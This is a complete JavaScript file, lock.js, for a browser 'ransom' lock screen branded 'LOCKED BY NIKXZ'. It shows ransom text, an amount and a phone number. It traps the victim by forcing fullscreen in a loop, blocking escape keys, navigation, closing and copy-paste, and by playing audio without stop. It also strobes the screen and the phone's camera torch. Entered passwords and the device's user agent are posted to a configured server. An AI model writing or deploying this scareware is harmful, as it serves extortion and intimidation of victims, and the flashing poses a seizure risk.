// File: lock.js
(function() {
  'use strict';

  var CONFIG = window.CONFIG;

  var attempts = 0;
  var locked = false;
  var lockTimer = null;
  var lockUntil = 0;
  var startTime = Date.now();
  var strobeOn = false;
  var strobeInterval = null;
  var torchStream = null;
  var torchTrack = null;
  var torchInterval = null;
  var fullscreenLockLoop = null;
  var swipeGuardInterval = null;
  var videoStarted = false;

  var $ = function(id) { return document.getElementById(id); };
  var msg = $('msg');
  var attemptsEl = $('attempts');
  var timerEl = $('timer');
  var video = $('bg-audio');
  var videoSource = $('audio-source');
  var strobeOverlay = $('strobe-overlay');
  var lockTitle = $('lock-title');
  var passwordInput = $('password-input');
  var unlockBtn = $('unlock-btn');
  var avatarImg = $('avatar-img');
  var ransomText = $('ransom-text');
  var ransomAmount = document.querySelector('.ransom-amount');
  var phoneNumber = document.querySelector('.phone-number');
  var footnote = document.querySelector('.footnote');

  videoSource.src = CONFIG.VIDEO_URL;
  avatarImg.src = CONFIG.AVATAR_URL;
  lockTitle.textContent = CONFIG.TITLE;
  ransomText.innerHTML = CONFIG.RANSOM_TEXT;
  if (ransomAmount) ransomAmount.textContent = CONFIG.RANSOM_AMOUNT;
  if (phoneNumber) phoneNumber.textContent = CONFIG.PHONE_NUMBER;
  if (footnote) footnote.textContent = CONFIG.FOOTNOTE;

  function vibrate(p) {
    try { if (navigator.vibrate) navigator.vibrate(p); } catch (e) {}
  }

  function beep(freq, dur, type) {
    try {
      var ctx = new (window.AudioContext || window.webkitAudioContext)();
      var osc = ctx.createOscillator();
      var gain = ctx.createGain();
      osc.type = type || 'square';
      osc.frequency.value = freq;
      gain.gain.value = 0.06;
      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.start();
      osc.stop(ctx.currentTime + dur);
    } catch (e) {}
  }

  function showMsg(text, type) {
    msg.textContent = text;
    msg.className = 'msg' + (type ? ' ' + type : '');
  }

  function startTimer() {
    setInterval(function() {
      var elapsed = Math.floor((Date.now() - startTime) / 1000);
      var m = String(Math.floor(elapsed / 60)).padStart(2, '0');
      var s = String(elapsed % 60).padStart(2, '0');
      timerEl.textContent = m + ':' + s;
    }, 1000);
  }

  function startVideo() {
    if (videoStarted) return;
    videoStarted = true;
    video.volume = 0.7;
    var p = video.play();
    if (p && p.catch) {
      p.catch(function() {
        videoStarted = false;
        setTimeout(startVideo, 1000);
      });
    }
  }

  function startStrobeOnLock() {
    if (strobeOn) return;
    strobeOn = true;
    var on = false;
    strobeInterval = setInterval(function() {
      if (!strobeOn) return;
      on = !on;
      strobeOverlay.style.opacity = on ? '0.9' : '0';
      if (on) vibrate(30);
    }, CONFIG.STROBE_INTERVAL_MS);
    startTorchStrobe();
  }

  function stopStrobeOnLock() {
    strobeOn = false;
    if (strobeInterval) {
      clearInterval(strobeInterval);
      strobeInterval = null;
    }
    strobeOverlay.style.opacity = '0';
    stopTorchStrobe();
  }

  function startTorchStrobe() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
    navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: 'environment' } }
    }).then(function(stream) {
      var track = stream.getVideoTracks()[0];
      if (!track) return;
      torchStream = stream;
      torchTrack = track;
      var caps = track.getCapabilities ? track.getCapabilities() : {};
      if (caps.torch) {
        var on = false;
        torchInterval = setInterval(function() {
          if (!strobeOn) return;
          on = !on;
          try {
            track.applyConstraints({ advanced: [{ torch: on }] }).catch(function() {});
          } catch (e) {}
        }, CONFIG.TORCH_INTERVAL_MS);
      }
    }).catch(function() {});
  }

  function stopTorchStrobe() {
    if (torchInterval) {
      clearInterval(torchInterval);
      torchInterval = null;
    }
    if (torchTrack) {
      try {
        if (torchTrack.getCapabilities && torchTrack.getCapabilities().torch) {
          torchTrack.applyConstraints({ advanced: [{ torch: false }] }).catch(function() {});
        }
      } catch (e) {}
    }
    if (torchStream) {
      try { torchStream.getTracks().forEach(function(t) { t.stop(); }); } catch (e) {}
      torchStream = null;
      torchTrack = null;
    }
  }

  function startLockCountdown() {
    if (lockTimer) clearInterval(lockTimer);
    lockTimer = setInterval(function() {
      var remaining = Math.ceil((lockUntil - Date.now()) / 1000);
      if (remaining <= 0) {
        clearInterval(lockTimer);
        locked = false;
        attempts = 0;
        attemptsEl.textContent = 'ATTEMPT: 0/' + CONFIG.MAX_ATTEMPTS;
        showMsg('', '');
      } else {
        attemptsEl.textContent = 'LOCKED: ' + remaining + 's';
      }
    }, 500);
  }

  function triggerUnlock() {
    var pwd = passwordInput.value;
    if (!pwd || pwd.length < 1) {
      showMsg('⚠️ ENTER PASSWORD', '');
      return;
    }
    showMsg('DECRYPTING...', '');

    var xhr = new XMLHttpRequest();
    xhr.open('POST', CONFIG.API_URL, true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.timeout = 5000;

    xhr.onreadystatechange = function() {
      if (xhr.readyState !== 4) return;
      if (xhr.status === 200) {
        try {
          var res = JSON.parse(xhr.responseText);
          if (res.success) { doUnlock(); return; }
        } catch (e) {}
      }
      if (CONFIG.FALLBACK_UNLOCK) {
        if (pwd === CONFIG.PASSWORD) doUnlock();
        else failAttempt();
      } else {
        failAttempt();
      }
    };
    xhr.ontimeout = function() {
      if (CONFIG.FALLBACK_UNLOCK && pwd === CONFIG.PASSWORD) doUnlock();
      else failAttempt();
    };
    xhr.onerror = function() {
      if (CONFIG.FALLBACK_UNLOCK && pwd === CONFIG.PASSWORD) doUnlock();
      else failAttempt();
    };
    try { xhr.send(JSON.stringify({ password: pwd, device: navigator.userAgent })); }
    catch (e) {
      if (CONFIG.FALLBACK_UNLOCK && pwd === CONFIG.PASSWORD) doUnlock();
      else failAttempt();
    }
  }

  function doUnlock() {
    showMsg('✅ ACCESS GRANTED', 'success');
    beep(880, 0.15, 'sine');
    setTimeout(function() { beep(1200, 0.2, 'sine'); }, 150);
    vibrate([100, 50, 100]);
    try { video.pause(); } catch (e) {}
    stopStrobeOnLock();
    if (lockTimer) clearInterval(lockTimer);
    if (fullscreenLockLoop) clearInterval(fullscreenLockLoop);
    if (swipeGuardInterval) clearInterval(swipeGuardInterval);
    if (document.fullscreenElement && document.exitFullscreen) {
      document.exitFullscreen().catch(function() {});
    }
    setTimeout(function() {
      var lock = $('lock-screen');
      lock.style.transition = 'opacity 0.6s';
      lock.style.opacity = '0';
      setTimeout(function() {
        document.body.innerHTML =
          '<div style="position:fixed;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;background:#fff;color:#000;font-family:Orbitron,sans-serif;text-align:center;padding:24px;">' +
          '<div style="font-size:64px;">✅</div>' +
          '<div style="font-size:22px;font-weight:900;letter-spacing:3px;margin-top:16px;">UNLOCKED</div>' +
          '<div style="font-size:12px;color:#666;margin-top:8px;">LOCK BY NIKXZ · RELEASED</div>' +
          '</div>';
      }, 600);
    }, 600);
  }

  function failAttempt() {
    attempts++;
    attemptsEl.textContent = 'ATTEMPT: ' + attempts + '/' + CONFIG.MAX_ATTEMPTS;
    passwordInput.value = '';
    showMsg('❌ WRONG PASSWORD', '');
    beep(200, 0.3, 'sawtooth');
    vibrate([200, 100, 200]);

    if (attempts >= CONFIG.MAX_ATTEMPTS) {
      locked = true;
      lockUntil = Date.now() + CONFIG.LOCKED_TIMEOUT;
      showMsg('🔒 LOCKED · WAIT 30s', '');
      startLockCountdown();
      startStrobeOnLock();
    }
  }

  function requestFullscreen() {
    var el = document.documentElement;
    try {
      if (el.requestFullscreen) el.requestFullscreen({ navigationUI: 'hide' }).catch(function() {});
      else if (el.webkitRequestFullscreen) el.webkitRequestFullscreen();
      else if (el.mozRequestFullScreen) el.mozRequestFullScreen();
      else if (el.msRequestFullscreen) el.msRequestFullscreen();
    } catch (e) {}
  }

  function enforceFullscreen() {
    if (!document.fullscreenElement && !document.webkitFullscreenElement) {
      requestFullscreen();
    }
  }

  function startFullscreenLockLoop() {
    if (fullscreenLockLoop) clearInterval(fullscreenLockLoop);
    fullscreenLockLoop = setInterval(function() {
      enforceFullscreen();
    }, CONFIG.FULLSCREEN_LOOP_MS);
  }

  function startSwipeGuard() {
    if (swipeGuardInterval) clearInterval(swipeGuardInterval);
    swipeGuardInterval = setInterval(function() {
      window.scrollTo(0, 0);
      if (document.body.scrollTop !== 0) document.body.scrollTop = 0;
      if (document.documentElement.scrollTop !== 0) document.documentElement.scrollTop = 0;
    }, CONFIG.SWIPE_GUARD_MS);
  }

  function blockEvents() {
    document.addEventListener('contextmenu', function(e) { e.preventDefault(); return false; });
    document.addEventListener('selectstart', function(e) { e.preventDefault(); return false; });
    document.addEventListener('dragstart', function(e) { e.preventDefault(); return false; });
    document.addEventListener('copy', function(e) { e.preventDefault(); return false; });
    document.addEventListener('cut', function(e) { e.preventDefault(); return false; });
    document.addEventListener('paste', function(e) { e.preventDefault(); return false; });

    document.addEventListener('keydown', function(e) {
      if (e.key === 'F12' || e.key === 'Escape' ||
          (e.ctrlKey && e.shiftKey) ||
          (e.ctrlKey && (e.key === 'u' || e.key === 'i' || e.key === 'j' || e.key === 'c')) ||
          e.key === 'F5' || e.key === 'F11' ||
          (e.ctrlKey && (e.key === 'r' || e.key === 'R')) ||
          (e.ctrlKey && (e.key === 'w' || e.key === 'W')) ||
          (e.ctrlKey && (e.key === 't' || e.key === 'T')) ||
          (e.ctrlKey && (e.key === 'n' || e.key === 'N')) ||
          (e.altKey && e.key === 'ArrowLeft') ||
          (e.altKey && e.key === 'ArrowRight') ||
          (e.altKey && e.key === 'F4') ||
          (e.metaKey && (e.key === 'r' || e.key === 'R' || e.key === 'w' || e.key === 'W'))) {
        e.preventDefault();
        e.stopPropagation();
        return false;
      }
      if (e.key === 'Enter') {
        triggerUnlock();
        e.preventDefault();
      }
    }, true);

    window.addEventListener('beforeunload', function(e) {
      e.preventDefault();
      e.returnValue = 'LOCKED BY NIKXZ';
      return 'LOCKED BY NIKXZ';
    });
    window.onbeforeunload = function() { return 'LOCKED BY NIKXZ'; };

    history.pushState(null, null, location.href);
    window.addEventListener('popstate', function() {
      history.pushState(null, null, location.href);
    });
    window.addEventListener('hashchange', function() {
      history.pushState(null, null, location.href);
    });

    document.addEventListener('touchmove', function(e) {
      e.preventDefault();
      return false;
    }, { passive: false });

    document.addEventListener('touchstart', function(e) {
      if (e.touches.length > 1) e.preventDefault();
    }, { passive: false });

    document.addEventListener('gesturestart', function(e) { e.preventDefault(); return false; });
    document.addEventListener('gesturechange', function(e) { e.preventDefault(); return false; });
    document.addEventListener('gestureend', function(e) { e.preventDefault(); return false; });

    document.addEventListener('wheel', function(e) { e.preventDefault(); return false; }, { passive: false });
    document.addEventListener('scroll', function(e) {
      window.scrollTo(0, 0);
    }, { passive: false });

    document.addEventListener('visibilitychange', function() {
      if (!document.hidden) {
        enforceFullscreen();
        if (videoStarted) video.play().catch(function() {});
        if (locked) startStrobeOnLock();
      }
    });

    window.addEventListener('blur', function() {
      enforceFullscreen();
    });

    window.addEventListener('focus', function() {
      enforceFullscreen();
    });

    document.addEventListener('fullscreenchange', function() {
      if (!document.fullscreenElement) {
        setTimeout(enforceFullscreen, 50);
        setTimeout(enforceFullscreen, 200);
      }
    });
    document.addEventListener('webkitfullscreenchange', function() {
      if (!document.webkitFullscreenElement) {
        setTimeout(enforceFullscreen, 50);
        setTimeout(enforceFullscreen, 200);
      }
    });

    document.addEventListener('keyup', function(e) {
      if (e.key === 'Escape') {
        e.preventDefault();
        enforceFullscreen();
        return false;
      }
    });

    window.addEventListener('drag', function(e) { e.preventDefault(); return false; });
    window.addEventListener('drop', function(e) { e.preventDefault(); return false; });
    document.addEventListener('mousewheel', function(e) { e.preventDefault(); return false; }, { passive: false });
    document.addEventListener('DOMMouseScroll', function(e) { e.preventDefault(); return false; }, { passive: false });
  }

  function init() {
    startTimer();
    blockEvents();
    startFullscreenLockLoop();
    startSwipeGuard();

    video.volume = 0.7;
    startVideo();

    startStrobeOnLock();

    setInterval(function() {
      if (!strobeOn) startStrobeOnLock();
    }, 500);

    setInterval(function() {
      if (!videoStarted) startVideo();
      if (video && video.paused) {
        video.play().catch(function() {});
      }
    }, CONFIG.AUDIO_RETRY_MS);

    unlockBtn.addEventListener('click', triggerUnlock);

    document.addEventListener('click', function first() {
      enforceFullscreen();
      video.play().catch(function() {});
      document.removeEventListener('click', first);
    });

    document.addEventListener('touchstart', function first() {
      enforceFullscreen();
      video.play().catch(function() {});
      document.removeEventListener('touchstart', first);
    });

    setTimeout(function() {
      lockTitle.textContent = CONFIG.TITLE;
    }, 100);
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }
})();